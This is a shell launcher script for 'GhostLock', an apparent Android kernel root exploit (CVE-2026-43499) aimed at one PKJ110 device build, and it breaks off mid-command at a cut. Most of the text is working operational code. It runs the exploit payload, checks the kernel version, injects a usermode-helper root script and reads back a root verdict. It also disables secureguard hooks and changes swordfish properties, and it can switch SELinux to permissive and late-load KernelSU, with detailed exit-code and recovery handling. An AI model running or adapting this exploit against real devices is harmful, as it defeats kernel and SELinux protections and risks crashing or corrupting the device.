#!/system/bin/sh
# GhostLock launcher for PKJ110 (CVE-2026-43499)
#
# Usage:
#   sh start.sh 1        # run the exploit; REBOOT required after a run
#   sh start.sh          # interactive menu
#
# Design notes (round 30, 2026-12-27):
#   * run_1 uses the CURRENT build (gl-aso.so); preload.so is a fallback only.
#   * Output is NOT discarded: it goes to /data/local/tmp/ghostlock-run.log and
#     is echoed back, so a run can be diagnosed with no PC attached.
#   * The run gets a timeout so a hang cannot wedge the launcher.
#   * Exit codes are a VERDICT, not merely "did the command run". See the
#     "Exit codes" table below. 0 is printed only when a root success was
#     verified AND no mandatory-reboot hazard remains.
#   * State/diagnostic files: ghostlock-run.log and ghostlock_swordfish.txt are
#     KEPT after a run (the root script and the watcher can still append to
#     the status file after the payload exits: root script bounded by
#     GHOSTLOCK_UMH_WAIT, 90 s default / 180 s max; watcher <= 20 attempts
#     x 2 s = 40 s with early exit on script markers / no su; a stale file
#     would also mask a fresh run). At the START of the next run, stale
#     status/script files are removed before launch.
#     The generated root script removes itself via its own EXIT trap.
#     GHOSTLOCK_CLEAN=1 restores persist.sys.swordfish.* to 1 via `su -c`
#     while root is live (see rc 10: restoring props while the secureguard
#     hooks are still zeroed is itself a REBOOT-NOW hazard).
#
# Exit codes (round 32) — precedence is top to bottom:
#   124  payload was parked by the timeout (SIGTERM grace expired, still live).
#        NOTHING was cleaned; REBOOT now. Only a read-only settle poll ran.
#   130  interrupted (INT/TERM trap): SIGTERM only to the payload group.
#   11   UMH PAGE DIRTY: the payload reported rc 11 or
#        ROOT_VERDICT=UMH_PAGE_DIRTY — a UMH injection may have left a fake
#        work_struct on the sprayed workqueue page (any failure after a link
#        attempt; head repaired best-effort when pointing at fake_entry;
#        SELinux kept permissive if dropped). Dirty is NOT success. start.sh
#        returns here BEFORE the boot_id check and CLEAN: NO su, no boot_id
#        read/repair, no CLEAN, no retry. REBOOT REQUIRED now.
#   2    UMH root UNCONFIRMED: payload rc 2, ROOT_VERDICT=UMH_UNCONFIRMED, or
#        payload rc 0 without a ROOT_VERDICT success token (diagnostic mode:
#        SLIDE_ONLY / BOOT_ID_LEAK_ONLY / KERNELSNITCH_ONLY / FOPS_DRYRUN,
#        older payload, or truncated verdict). Also a payload rc 1/3/4 in a
#        run that saw an UMH attempt (script enter / UMH token) but no fresh
#        RESULT+end verdict (see 1/3/4 below). NOT success, no fallback.
#        (A usage error also exits 2 — historic behaviour.)
#   6    boot_id was POLLUTED or MALFORMED after the run (snapshot retained;
#        never a success even if root worked).
#   5    GHOSTLOCK_CLEAN=1 requested but restoring the swordfish props failed
#        (no live su, or props did not read back 1). Requires manual restore.
#   10   payload returned 0 with a verified root success, but a REBOOT IS
#        REQUIRED: H-1 hazard (the C marker `[!!] H-1:` / `REBOOT REQUIRED` in
#        THIS run's new log lines; secureguard attempted and either swordfish
#        prop still reads 1; or GHOSTLOCK_SWORDFISH=1 was requested but no
#        fresh UMH verdict confirms sf=1), SELinux not restored to its
#        pre-run enforce value (post-run file or RESULT/end enforce), or
#        CLEAN restored the props while KSU/hooks are still live. Read the
#        `[!!] REBOOT REQUIRED` lines. rc 10 is ONLY used when the payload
#        itself returned 0 — a failed payload rc (1/3/4) is never masked.
#   0    verified root success AND no hazard above. Normally requires either
#        GHOSTLOCK_NO_SECUREGUARD=1* (secureguard skipped) or a verified
#        GHOSTLOCK_SWORDFISH=1 mitigation.
#   1/3/4  payload's own failure code (generic failure / KASLR-slide failure /
#        KERNELSNITCH leak miss). Passed through unchanged EXCEPT in a run
#        that saw an UMH attempt without a fresh RESULT+end verdict: then it
#        is reported as rc 2 (UMH unconfirmed), never as success. rc 143
#        stays 143.
#   143  payload died from the timeout SIGTERM during the grace period before
#        it could return its own code — passed through unchanged, never
#        success, EXCEPT where a higher-precedence mapping above applies:
#        11 (rc 11 or the UMH_PAGE_DIRTY token), 6 (boot_id polluted) or
#        5 (GHOSTLOCK_CLEAN failed) still win over 143. 2 does NOT: rc 143
#        is never promoted to "unconfirmed" by a late token. (A parked
#        payload is 124, above.)
#
# Diagnostic-only modes (never root success, rc 0 included; start.sh itself
# does not enable them, but they can be inherited through the environment):
#   GHOSTLOCK_SLIDE_ONLY=1 (rc 0/1), GHOSTLOCK_BOOT_ID_LEAK_ONLY=1 (rc
#   0/1/2), GHOSTLOCK_KERNELSNITCH_ONLY=1 (rc 0/2/4), GHOSTLOCK_FOPS_DRYRUN=1
#   (rc 0). They print no ROOT_VERDICT; start.sh maps a token-less rc 0 to 2.
#
# Env passthrough (all optional):
#   GHOSTLOCK_MAGICA=<v>          ON iff v starts with '1' (passes v to the
#                                 payload, whose check is the same). Opt-in:
#                                 `ksud late-load` (loads KSU, resident until
#                                 reboot). Default 0 = pure in-memory root.
#   GHOSTLOCK_SWORDFISH=1         ON only if EXACTLY "1" (and NO_SWORDFISH is
#                                 not on): zero both persist.sys.swordfish.*
#                                 props via the watcher/root script.
#   GHOSTLOCK_NO_SWORDFISH=<v>    ON iff v starts with '1' (disables watcher).
#   GHOSTLOCK_NO_SECUREGUARD=<v>  ON iff v starts with '1' (skip step 6; no
#                                 H-1 hazard). Default: secureguard attempted.
#   GHOSTLOCK_CLEAN=1             restore persist.sys.swordfish.* to 1 via
#                                 `su -c` at the end if root is still live.
#   GHOSTLOCK_TIMEOUT=<sec>       payload timeout, 5..3600 (default 300).
#                                 Note: the payload waits up to UMH_WAIT only
#                                 AFTER execve succeeds and the deadline above
#                                 starts earlier; keep TIMEOUT >= UMH_WAIT + a
#                                 margin (>90 default) or lower UMH_WAIT.
#   GHOSTLOCK_UMH_WAIT=<sec>      passed through to the payload: max seconds it
#                                 waits for the UMH `script RESULT` (default
#                                 90, 1..180). start.sh additionally polls the
#                                 status file for up to GHOSTLOCK_SETTLE seconds
#                                 after the payload exits (timeout included).
#   GHOSTLOCK_SETTLE=<sec>        post-payload settle poll, 0..120 (default 20).
#   GHOSTLOCK_KILL_AFTER_TERM=<sec> grace after the timeout SIGTERM, 0..120
#                                 (default 30; invalid -> 30). No SIGKILL ever.
#
# Predicates match the payload exactly (see fops.c / umh_root.c round 30):
#   MAGICA on         : GHOSTLOCK_MAGICA starts with '1'
#   SWORDFISH on      : GHOSTLOCK_SWORDFISH == "1" and NO_SWORDFISH !~ ^1
#   NO_SECUREGUARD on : GHOSTLOCK_NO_SECUREGUARD starts with '1'
#   H-1 marker (C)    : a new log line containing `[!!] H-1:` and
#                       `REBOOT REQUIRED` (emitted only if secureguard was
#                       attempted and the SWORDFISH watcher will not run).

TMP_DIR="/data/local/tmp"
ASO="$TMP_DIR/gl-aso.so"
ASO_OLD="$TMP_DIR/preload.so"
LOG="$TMP_DIR/ghostlock-run.log"
SF="$TMP_DIR/ghostlock_swordfish.txt"

# Round 42: only the verified current build gl-aso.so is used by default.
# Falling back silently to an unversioned old preload.so was unsafe; it is
# permitted ONLY when explicitly opted in via GHOSTLOCK_ALLOW_OLD_SO=1.
pick_so() {
    if [ -r "$ASO" ]; then
        echo "$ASO"
    elif [ "${GHOSTLOCK_ALLOW_OLD_SO:-0}" = "1" ] && [ -r "$ASO_OLD" ]; then
        echo "$ASO_OLD"
    else
        echo ""
    fi
}

# Round 42: zombie-aware liveness test (kill -0 returns 0 for a zombie child
# until we wait() it, which previously fooled the timeout loop into declaring
# a cleanly-exited payload "parked" at the deadline).
_pid_state() {
    awk '{print $3; exit}' "/proc/$1/stat" 2>/dev/null
}
_pid_alive() {
    [ -n "${1:-}" ] || return 1
    _st="$(_pid_state "$1")"
    [ -n "$_st" ] && [ "$_st" != "Z" ]
}

# INT/TERM handler: installed BEFORE setsid starts (guards empty _pid).
# Sends SIGTERM to the payload group, gives up to 8s grace, then reports
# loudly and exits 124 if the payload parked (never silently exit 130).
_on_start_signal() {
    trap - INT TERM
    if [ -n "${_pid:-}" ] && _pid_alive "$_pid"; then
        kill -TERM -"$_pid" 2>/dev/null || kill -TERM "$_pid" 2>/dev/null
        _sg=0
        while [ "$_sg" -lt 8 ] && _pid_alive "$_pid"; do
            _sg=$((_sg + 1))
            sleep 1
        done
        if _pid_alive "$_pid"; then
            echo "[!!] REBOOT REQUIRED (payload parked pid=$_pid after SIGTERM)." | tee -a "$LOG"
            echo "[!!] Do NOT Ctrl-C, do NOT kill it, do NOT re-run GhostLock." | tee -a "$LOG"
            exit 124
        fi
    fi
    if [ -n "${_pid:-}" ]; then
        wait "$_pid" 2>/dev/null
    fi
    exit 130
}

# --- round 30: predicates shared with the payload (fops.c / umh_root.c) ----
# MAGICA, NO_SWORDFISH and NO_SECUREGUARD are ON iff the value starts with
# '1'; SWORDFISH is ON only for the exact string "1".
_pfx1() {
    case "$1" in
        1*) return 0 ;;
        *) return 1 ;;
    esac
}
_magica_on() { _pfx1 "${GHOSTLOCK_MAGICA:-0}"; }
_sf_on() { [ "${GHOSTLOCK_SWORDFISH:-0}" = "1" ] && ! _pfx1 "${GHOSTLOCK_NO_SWORDFISH:-0}"; }
_sg_on() { ! _pfx1 "${GHOSTLOCK_NO_SECUREGUARD:-0}"; }

# One absolute path, and only if it is executable and actually answers.
_su_bin="/system/bin/su"
_su_ok() {
    [ -x "$_su_bin" ] && "$_su_bin" -c true >/dev/null 2>&1
}

# AUDIT H-1: secureguard neutralization (step 6) runs by default, but the
# Swordfish mitigation is opt-in (GHOSTLOCK_SWORDFISH=1). Zeroed secureguard
# hooks break ColorOS' launch-time AOT fd path; if persist.sys.swordfish.*
# is still 1, any app launched afterwards can crash. Warn when the default
# path leaves that hazard in place. Read-only: getprop only.
_sf_prop_warn() {
    _sf_on && return 0
    _sg_on || return 0   # secureguard was skipped: no hooks zeroed
    _h1_la="$(getprop persist.sys.swordfish.launchapp.enable 2>/dev/null)"
    _h1_in="$(getprop persist.sys.swordfish.installapp.enable 2>/dev/null)"
    if [ "$_h1_la" = "1" ] || [ "$_h1_in" = "1" ]; then
        echo "[!!] H-1: GHOSTLOCK_SWORDFISH=$_sf (mitigation OFF) while" \
             "secureguard neutralization is ON and swordfish props are" \
             "launch=[$_h1_la] install=[$_h1_in]." | tee -a "$LOG"
        echo "[!!] Apps launched after this run can crash on the broken AOT" \
             "fd path. Reboot when done, or enable GHOSTLOCK_SWORDFISH=1" \
             "(with GHOSTLOCK_MAGICA=1) to set both props to 0." \
             | tee -a "$LOG"
    fi
}

# ---- round 30 / round 32: status-file verdict parser ----------------------
# $SF is plain echo output (NO color escapes), so line anchors are valid HERE
# (unlike $LOG, whose pr_success/pr_warning lines start with ESC[3xm).
# Only complete, newline-terminated lines count. A verdict is a `script
# RESULT ...` line FOLLOWED by a later `script end ...` line.
#
# Round 32 (CROSS-F3) / round 34 (DOC-1): the shell parser is a
# presentation and hazard gate, NOT the authority on freshness: authority
# is the payload rc plus its ROOT_VERDICT token, and what the payload
# reports is decided by the C parser (umh_sf_poll in umh_root.c). The two
# parsers are not identical:
#   * pairing: the shell takes the LAST RESULT line that has an end after
#     it, then the first end after that RESULT (the old code took the last
#     RESULT and the last end independently, so they could come from
#     different batches); the C parser takes the FIRST RESULT and the
#     first end after it;
#   * timestamps: the shell regexes accept any digits for ts= (no range or
#     freshness check); the C parser requires RESULT ts > 0 and
#     ts <= now + 3600, and end ts >= RESULT ts (and <= now + 3600);
#   * line shape: both are end-of-line anchored ($), so trailing junk
#     (e.g. a half-written extra field) rejects the line. The shell is
#     STRICTER than C here: C trims trailing spaces/tabs, strips a trailing
#     CR and so accepts `\r\n`; the shell regexes reject trailing
#     whitespace and CRLF;
#   * the pair must agree on all fields (ksu, sf, enforce). A mismatched
#     RESULT/end pair is NOT a fresh verdict (_sf_verdict_fresh=0), so an
#     UMH_VERIFIED rc 0 with such a pair becomes rc 2 (unconfirmed).
# Consequence: a shell-only divergence can only REJECT a verdict the C
# parser would accept (-> rc 2); it can never turn a failure into success
# (_verified=1 needs rc 0 + a success token + a fresh pair). Never a false
# success.
# Sets:
#   _sf_enter_seen, _sf_res_ln/_sf_end_ln, _sf_res_k/sf/e/ts,
#   _sf_end_k/sf/e/ts, _sf_complete, _sf_pair_ok, _sf_verdict_fresh,
#   _sf_env_ok, _sf_ok, _w_ok, _w_fail
_sf_parse() {
    _sf_enter_seen=0; _sf_res_ln=""; _sf_end_ln=""
    _sf_res_k=""; _sf_res_sf=""; _sf_res_e=""; _sf_res_ts=""
    _sf_end_k=""; _sf_end_sf=""; _sf_end_e=""; _sf_end_ts=""
    _sf_complete=0; _sf_pair_ok=0
    _sf_verdict_fresh=0; _sf_env_ok=0; _sf_ok=0; _w_ok=0; _w_fail=0
    [ -f "$SF" ] && [ ! -L "$SF" ] || return 0
    case "$(tail -c 1 "$SF" 2>/dev/null | wc -l | tr -d " ")" in
        1) _sf_complete=1 ;;
    esac
    # Round 42: ONE awk open & pass over $SF (no grep-then-sed TOCTOU, no O(N^2)
    # shell loop). Strict 6-field shape, ksu/sf in {0,1}, ts>0 and <= now+3600.
    # Pair = last RESULT having a later end, then the first end after it;
    # additionally require end_ts >= res_ts and equal k/sf/enforce fields.
    _now_s="$(date +%s)"
    _sf_out="$(awk -v now="$_now_s" '
        /^script enter / { ent = 1 }
        /^watcher RESULT=OK / { wok = 1 }
        /^watcher RESULT=FAIL / { wfl = 1 }
        $0 ~ /^script RESULT ksu=[01] sf=[01] enforce=[0-9]+ ts=[0-9]+$/ {
            split($6, a, "="); t = a[2] + 0;
            if (t > 0 && t <= now + 3600) {
                nr++; rl[nr] = NR;
                split($3, k, "="); split($4, f, "="); split($5, e, "=");
                rk[nr] = k[2]; rs[nr] = f[2]; re[nr] = e[2]; rt[nr] = t;
            }
        }
        $0 ~ /^script end ksu=[01] sf=[01] enforce=[0-9]+ ts=[0-9]+$/ {
            split($6, a, "="); t = a[2] + 0;
            if (t > 0 && t <= now + 3600) {
                ne++; el[ne] = NR;
                split($3, k, "="); split($4, f, "="); split($5, e, "=");
                ek[ne] = k[2]; es[ne] = f[2]; ee[ne] = e[2]; et[ne] = t;
            }
        }
        END {
            bri = 0; bei = 0; dri = 0; dei = 0;
            for (i = nr; i >= 1; i--) {
                found = 0;
                for (j = 1; j <= ne; j++) {
                    if (el[j] > rl[i]) { found = j; break; }
                }
                if (found) {
                    if (!dri) { dri = i; dei = found; }
                    if (et[found] >= rt[i]) { bri = i; bei = found; break; }
                }
            }
            if (!bri) { bri = dri; bei = dei; }
            if (bri && bei) {
                printf "res_ln=%d end_ln=%d rk=%s rs=%s re=%s rt=%d ek=%s es=%s ee=%s et=%d ", rl[bri], el[bei], rk[bri], rs[bri], re[bri], rt[bri], ek[bei], es[bei], ee[bei], et[bei];
                if (el[bei] > rl[bri] && et[bei] >= rt[bri] && rk[bri] == ek[bei] && rs[bri] == es[bei] && re[bri] == ee[bei]) printf "ok=1 ";
            }
            printf "ent=%d wok=%d wfl=%d\n", ent+0, wok+0, wfl+0;
        }
    ' "$SF" 2>/dev/null)"
    _sf_ent=0; _sf_wok=0; _sf_wfl=0; _sf_ok_tok=0
    for _kv in $_sf_out; do
        case "$_kv" in
            res_ln=*) _sf_res_ln="${_kv#res_ln=}" ;;
            end_ln=*) _sf_end_ln="${_kv#end_ln=}" ;;
            rk=*)  _sf_res_k="${_kv#rk=}" ;;
            rs=*)  _sf_res_sf="${_kv#rs=}" ;;
            re=*)  _sf_res_e="${_kv#re=}" ;;
            rt=*)  _sf_res_ts="${_kv#rt=}" ;;
            ek=*)  _sf_end_k="${_kv#ek=}" ;;
            es=*)  _sf_end_sf="${_kv#es=}" ;;
            ee=*)  _sf_end_e="${_kv#ee=}" ;;
            et=*)  _sf_end_ts="${_kv#et=}" ;;
            ok=1)  _sf_ok_tok=1 ;;
            ent=*) _sf_ent="${_kv#ent=}" ;;
            wok=*) _sf_wok="${_kv#wok=}" ;;
            wfl=*) _sf_wfl="${_kv#wfl=}" ;;
        esac
    done
    [ "$_sf_ent" = "1" ] && _sf_enter_seen=1
    [ "$_sf_wok" = "1" ] && _w_ok=1
    [ "$_sf_wfl" = "1" ] && _w_fail=1
    if [ "$_sf_complete" = "1" ] && [ "$_sf_ok_tok" = "1" ] && \
       [ -n "$_sf_res_ln" ] && [ -n "$_sf_end_ln" ] && \
       [ "$_sf_end_ln" -gt "$_sf_res_ln" ] && \
       { [ "$_sf_res_k" = "0" ] || [ "$_sf_res_k" = "1" ]; } && \
       { [ "$_sf_res_sf" = "0" ] || [ "$_sf_res_sf" = "1" ]; } && \
       [ -n "$_sf_res_ts" ] && [ "$_sf_res_ts" -gt 0 ] && \
       [ "$_sf_end_ts" -ge "$_sf_res_ts" ] && \
       [ "$_sf_res_k" = "$_sf_end_k" ] && \
       [ "$_sf_res_sf" = "$_sf_end_sf" ] && \
       [ "$_sf_res_e" = "$_sf_end_e" ]; then
        _sf_pair_ok=1
        _sf_verdict_fresh=1
    fi
    if [ "$_sf_verdict_fresh" = "1" ]; then
        if [ -n "$_enf_before" ]; then
            [ "$_sf_res_e" = "$_enf_before" ] && \
                [ "$_sf_end_e" = "$_enf_before" ] && _sf_env_ok=1
        else
            # Baseline unknown: only enforce=1 at both ends is safe.
            [ "$_sf_res_e" = "1" ] && [ "$_sf_end_e" = "1" ] && _sf_env_ok=1
        fi
    fi
    if [ "$_sf_env_ok" = "1" ] && [ "$_sf_res_sf" = "1" ] && \
       [ "$_sf_end_sf" = "1" ]; then
        # Round 32 (UMH-F2 shell side): SWORDFISH is confirmed only when the
        # pair also says ksu=1 in GHOSTLOCK_MAGICA mode. Non-MAGICA runs
        # legitimately report ksu=0 (KSU is not supposed to be loaded), so
        # ksu is NOT required there.
        if _magica_on; then
            [ "$_sf_res_k" = "1" ] && [ "$_sf_end_k" = "1" ] && _sf_ok=1
        else
            _sf_ok=1
        fi
    fi
}

# Read-only poll: wait up to $1 seconds for this run's verdict and (when a
# SWORDFISH watcher was expected) its watcher RESULT line. Never writes or
# removes $SF. Sets _settle_timedout=1 if the budget ran out first.
_sf_settle() {
    _si=0
    _settle_timedout=0
    # A timeout while the verdict is ALREADY fresh only means the watcher
    # RESULT line never showed up (e.g. fork failed). It must NOT downgrade a
    # verified verdict to rc 2: the hazard block decides (rc 10 if sf_ok!=1,
    # rc 0 if sf=1 was confirmed). _watcher_timedout records that case.
    _watcher_timedout=0
    while :; do
        _sf_parse
        if [ "$_sf_verdict_fresh" = "1" ]; then
            # Round 32 SH-1: _sf_on is a FUNCTION. The old test compared the
            # undefined variable "$_sf_on" (empty in dash) with "1" — always
            # false, so the watcher-wait branch and _watcher_timedout were dead.
            if _sf_on && [ "$_rc" != "124" ] && \
               [ "$_rc" != "143" ] && [ "$_w_ok" != "1" ] && \
               [ "$_w_fail" != "1" ]; then
                :   # verdict seen; give the watcher its short turn
            else
                break
            fi
        fi
        if [ "$_si" -ge "$1" ]; then
            _settle_timedout=1
            if [ "$_sf_verdict_fresh" = "1" ]; then
                _watcher_timedout=1
            fi
            break
        fi
        _si=$((_si + 1))
        sleep 1
    done
}

run_1() {
    # Round 42 (M-11): kernel release gate before touching any kernel state.
    _krel="$(uname -r 2>/dev/null)"
    if [ "$_krel" != "6.6.89-android15-8-gf4dc45704e54-abogki446052083-4k" ] && \
       [ "${GHOSTLOCK_ALLOW_KERNEL_MISMATCH:-0}" != "1" ]; then
        echo "[!] kernel release mismatch: [$_krel] != 6.6.89-android15-8-gf4dc45704e54-abogki446052083-4k (set GHOSTLOCK_ALLOW_KERNEL_MISMATCH=1 to override)"
        return 78
    fi
    # Round 42: single-instance atomic mkdir lock. (mksh marks exec-opened fds
    # FD_CLOEXEC, so a child flock(1) sees EBADF on fd 8 — never rely on that.)
    _LOCKD="$TMP_DIR/.ghostlock.lockdir"
    if [ "${GHOSTLOCK_NO_LOCK:-0}" = "1" ]; then
        _run_1_impl "$@"
        return $?
    fi
    _got=0
    for _try in 1 2; do
        if mkdir "$_LOCKD" 2>/dev/null; then _got=1; break; fi
        _lp="$(cat "$_LOCKD/pid" 2>/dev/null)"
        _st=""
        if [ -n "$_lp" ]; then _st="$(awk '{print $3}' "/proc/$_lp/stat" 2>/dev/null)"; fi
        if [ -n "$_st" ] && [ "$_st" != "Z" ]; then
            echo "[!] another start.sh instance (pid=$_lp) is running — refusing concurrent run"
            return 9
        fi
        # Also refuse if an orphan ghostlock-run group is still alive.
        _any=0
        for _pd in /proc/[0-9]*; do
            if [ -r "$_pd/cmdline" ] && { tr "\0" " " < "$_pd/cmdline" 2>/dev/null || true; } | grep -q "ghostlock-run"; then _any=1; break; fi
        done
        if [ "$_any" = "1" ]; then
            echo "[!] a ghostlock-run payload process is still active — refusing concurrent run"
            return 9
        fi
        rm -rf "$_LOCKD" 2>/dev/null
    done
    if [ "$_got" != "1" ]; then
        echo "[!] could not acquire $_LOCKD — refusing run"
        return 9
    fi
    echo "$$" > "$_LOCKD/pid" 2>/dev/null
    _run_1_impl "$@"
    _lrc=$?
    rm -rf "$_LOCKD" 2>/dev/null
    return $_lrc
}

_run_1_impl() {
    cd "$TMP_DIR" 2>/dev/null || return 1
    _so="$(pick_so)"
    if [ -z "$_so" ]; then
        echo "[!] no payload found ($ASO missing; set GHOSTLOCK_ALLOW_OLD_SO=1 to allow legacy preload.so)"
        return 1
    fi
    if [ "$_so" = "$ASO_OLD" ]; then
        echo "[!] GHOSTLOCK_ALLOW_OLD_SO=1: explicitly using legacy $ASO_OLD" | tee -a "$LOG"
    fi

    _to="${GHOSTLOCK_TIMEOUT:-300}"

    # AUDIT M-7: validate the timeout before it reaches shell arithmetic
    # (`_deadline=$(( $(date +%s) + _to ))`). Empty, non-numeric, negative
    # and leading-zero values are rejected and fall back to the default;
    # the accepted range is 5..3600 seconds.
    case "$_to" in
        ''|*[!0-9]*|0*) _to=300 ;;
        *) if [ "$_to" -lt 5 ] || [ "$_to" -gt 3600 ]; then _to=300; fi ;;
    esac

    # Default is pure in-memory root (no ksud late-load, no KSU modules left
    # running, no swordfish prop changes). Set GHOSTLOCK_MAGICA=1 to load KSU
    # and GHOSTLOCK_SWORDFISH=1 to apply the swordfish AOT mitigation.
    _magica="${GHOSTLOCK_MAGICA:-0}"
    _sf="${GHOSTLOCK_SWORDFISH:-0}"

    # Round 30: validated numeric passthrough/knobs. GHOSTLOCK_UMH_WAIT is
    # handed to the payload (umh_verify_wait_seconds(): 1..180, default 90).
    # The payload only waits AFTER execve succeeds; the payload timeout below
    # starts earlier, so the operator must keep _to >= UMH_WAIT + overhead
    # (default 300 vs 90). Values outside the ranges are ignored (defaults).
    _umh_wait="${GHOSTLOCK_UMH_WAIT:-90}"
    case "$_umh_wait" in
        ''|*[!0-9]*|0*) _umh_wait=90 ;;
        *) if [ "$_umh_wait" -lt 1 ] || [ "$_umh_wait" -gt 180 ]; then _umh_wait=90; fi ;;
    esac
    _set="${GHOSTLOCK_SETTLE:-20}"
    case "$_set" in
        ''|*[!0-9]*) _set=20 ;;
        *) if [ "$_set" -gt 120 ]; then _set=120; fi ;;
    esac
    # Never trust an unvalidated number in the grace arithmetic below.
    _grace="${GHOSTLOCK_KILL_AFTER_TERM:-30}"
    case "$_grace" in
        ''|*[!0-9]*) _grace=30 ;;
        *) if [ "$_grace" -gt 120 ]; then _grace=120; fi ;;
    esac

    # Per-run state (reset before anything is logged for this run).
    _enf_before=""
    _bid_bad=0
    _h1_hazard=0
    _unconfirmed=0
    _clean_failed=0
    _settle_timedout=0; _watcher_timedout=0
    _verified=0
    _rv=""
    _sf_enter_seen=0; _sf_verdict_fresh=0; _sf_ok=0; _sf_env_ok=0
    _sf_res_k=""; _sf_res_sf=""; _sf_res_e=""; _sf_res_ts=""
    _sf_end_k=""; _sf_end_sf=""; _sf_end_e=""; _sf_end_ts=""
    _w_ok=0; _w_fail=0
    _sf_prop_warn

    # AUDIT M-4 / round 32 UMH-F5: the detached Swordfish watcher keeps
    # writing the props to 0 while it is alive. Its own bound is <= 20
    # attempts x 2 s = 40 s, and it exits early on the script markers / when
    # su is gone — NOT a fixed tail. GHOSTLOCK_CLEAN=1 then restores them
    # to 1 while the watcher may still be alive: the two fight each other.
    if [ "$_sf" = "1" ] && [ "$GHOSTLOCK_CLEAN" = "1" ]; then
        echo "[!] GHOSTLOCK_SWORDFISH=1 with GHOSTLOCK_CLEAN=1: the detached" \
             "watcher (<= 20 x 2 s = 40 s, early exit) may keep writing 0" \
             "after CLEAN restores 1. Use one or the other." \
             | tee -a "$LOG"
    fi

    # =====================================================================
    # AUDIT A-4 (round 20, 2026-12-12): snapshot boot_id BEFORE the run.
    #
    # Why this is the earliest possible point: the GhostLock slide stage
    # overwrites the boot_id buffer DURING pselect, which happens well before
    # any cleanup hook can run. If we only compare afterwards, we can detect
    # pollution but we cannot know the original value — and the original value
    # is exactly what is needed to repair it.
    #
    # The snapshot is the ONLY trustworthy copy: once polluted, /proc reports
    # the corrupted bytes, so a post-hoc reader has nothing to restore to.
    #
    # AUDIT A-9 (round 21, 2026-12-12): the FIRST version of this block had a
    # data-destroying bug. When /proc already read back malformed it did
    #
    #     rm -f "$TMP_DIR/.ghostlock_bid_before"
    #
    # i.e. it deleted the only surviving record of the true UUID at exactly the
    # moment that record is worth everything. Sequence that loses the device:
    #   run #1 pollutes boot_id and crashes before restoring  -> snapshot saved
    #   operator runs start.sh again to try to fix it          -> `rm` deletes it
    #   now neither /proc nor the file knows the original UUID -> reboot only
    # That is the 2026-12-12 incident repeating itself, one run later.
    #
    # Fix: keep the snapshot, and tag it with this boot's epoch (btime) so a
    # snapshot from a PREVIOUS boot (where boot_id is regenerated and therefore
    # meaningless) can be distinguished from one taken earlier in THIS boot
    # (which is the real restore target).
    #
    # File format, 2 lines:  <btime epoch> \n <uuid>
    # =====================================================================
    _SNAP="$TMP_DIR/.ghostlock_bid_before"
    _boot_epoch="$(awk '/^btime /{print $2; exit}' /proc/stat 2>/dev/null)"
    [ -z "$_boot_epoch" ] && _boot_epoch=0

    _bid_before="$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)"
    _bid_before_ok=0
    case "$_bid_before" in
        [0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f]-4[0-9a-f][0-9a-f][0-9a-f]-[89ab][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f])
            _bid_before_ok=1
            ;;
    esac

    # Salvage a snapshot left by an earlier run in THIS boot. This value is the
    # authoritative restore target for the post-run check even if this run
    # cannot produce a fresh one.
    _salvaged_uuid=""
    if [ -f "$_SNAP" ] && [ ! -L "$_SNAP" ]; then
        _snap_boot="$(sed -n '1p' "$_SNAP" 2>/dev/null)"
        _snap_uuid="$(sed -n '2p' "$_SNAP" 2>/dev/null)"
        case "$_snap_uuid" in
            [0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f]-4[0-9a-f][0-9a-f][0-9a-f]-[89ab][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f])
                if [ "$_snap_boot" = "$_boot_epoch" ]; then
                    _salvaged_uuid="$_snap_uuid"
                fi
                ;;
        esac
        if [ -z "$_salvaged_uuid" ]; then
            # Stale (previous boot) or garbled: boot_id is regenerated each
            # boot, so such a record cannot be a restore target. Safe to drop.
            rm -f "$_SNAP" 2>/dev/null
        fi
    fi

    if [ "$_bid_before_ok" = "1" ]; then
        _snap_tmp="$_SNAP.tmp.$$"; if printf '%s\n%s\n' "$_boot_epoch" "$_bid_before" > "$_snap_tmp" 2>/dev/null; then mv -f "$_snap_tmp" "$_SNAP" 2>/dev/null; fi; rm -f "$_snap_tmp" 2>/dev/null
        echo "[*] boot_id snapshot BEFORE: [$_bid_before]" | tee -a "$LOG"
    elif [ -n "$_salvaged_uuid" ]; then
        # Do NOT touch the file: it is now the only copy of the true UUID.
        echo "[!] boot_id is ALREADY malformed before this run: [$_bid_before]" \
             | tee -a "$LOG"
        echo "[!] But an earlier run in THIS boot saved the true value:" \
             | tee -a "$LOG"
        echo "[!]   retained restore target: [$_salvaged_uuid]" | tee -a "$LOG"
        echo "[!] (snapshot kept; it is the only copy — do not delete it)" \
             | tee -a "$LOG"
    else
        echo "[!] boot_id is ALREADY malformed before the run: [$_bid_before]" \
             | tee -a "$LOG"
        echo "[!] No trustworthy restore target will be available." \
             | tee -a "$LOG"
    fi

    # Round 30: SELinux enforce baseline (the payload reads the same kernel
    # node and splices it into the UMH script as SEL_ORIG; the script restores
    # it and reports it in RESULT/end). Used by the settle verdict check.
    _enf_before="$(cat /sys/fs/selinux/enforce 2>/dev/null)"
    case "$_enf_before" in
        0|1) ;;
        *) _enf_before="" ;;
    esac

    # Round 30 retention change: $SF, ghostlock-run.log and the boot_id
    # snapshot are NOT deleted after a run. The UMH script and the watcher can
    # still be writing $SF after the payload exits (the payload may return 2
    # while the script is still settling). Round 32 UMH-F5: there is NO
    # fixed tail — the root script is bounded by GHOSTLOCK_UMH_WAIT (90 s
    # default, 180 s max), the watcher by 20 x 2 s = 40 s with early exit, and
    # the settle poll below by GHOSTLOCK_SETTLE (default 20 s, max 120 s)
    # inside a payload timeout of GHOSTLOCK_TIMEOUT (default 300 s). The
    # settle poll reads $SF after the payload exits. A stale $SF would ALSO
    # mask a fresh run, so only remove stale state HERE, before launch. The two
    # generated scripts also remove themselves via their own EXIT traps; if a
    # shell was killed, the next run removes the leftovers.
    rm -f "$SF" "$TMP_DIR/.ghostlock_root.sh" \
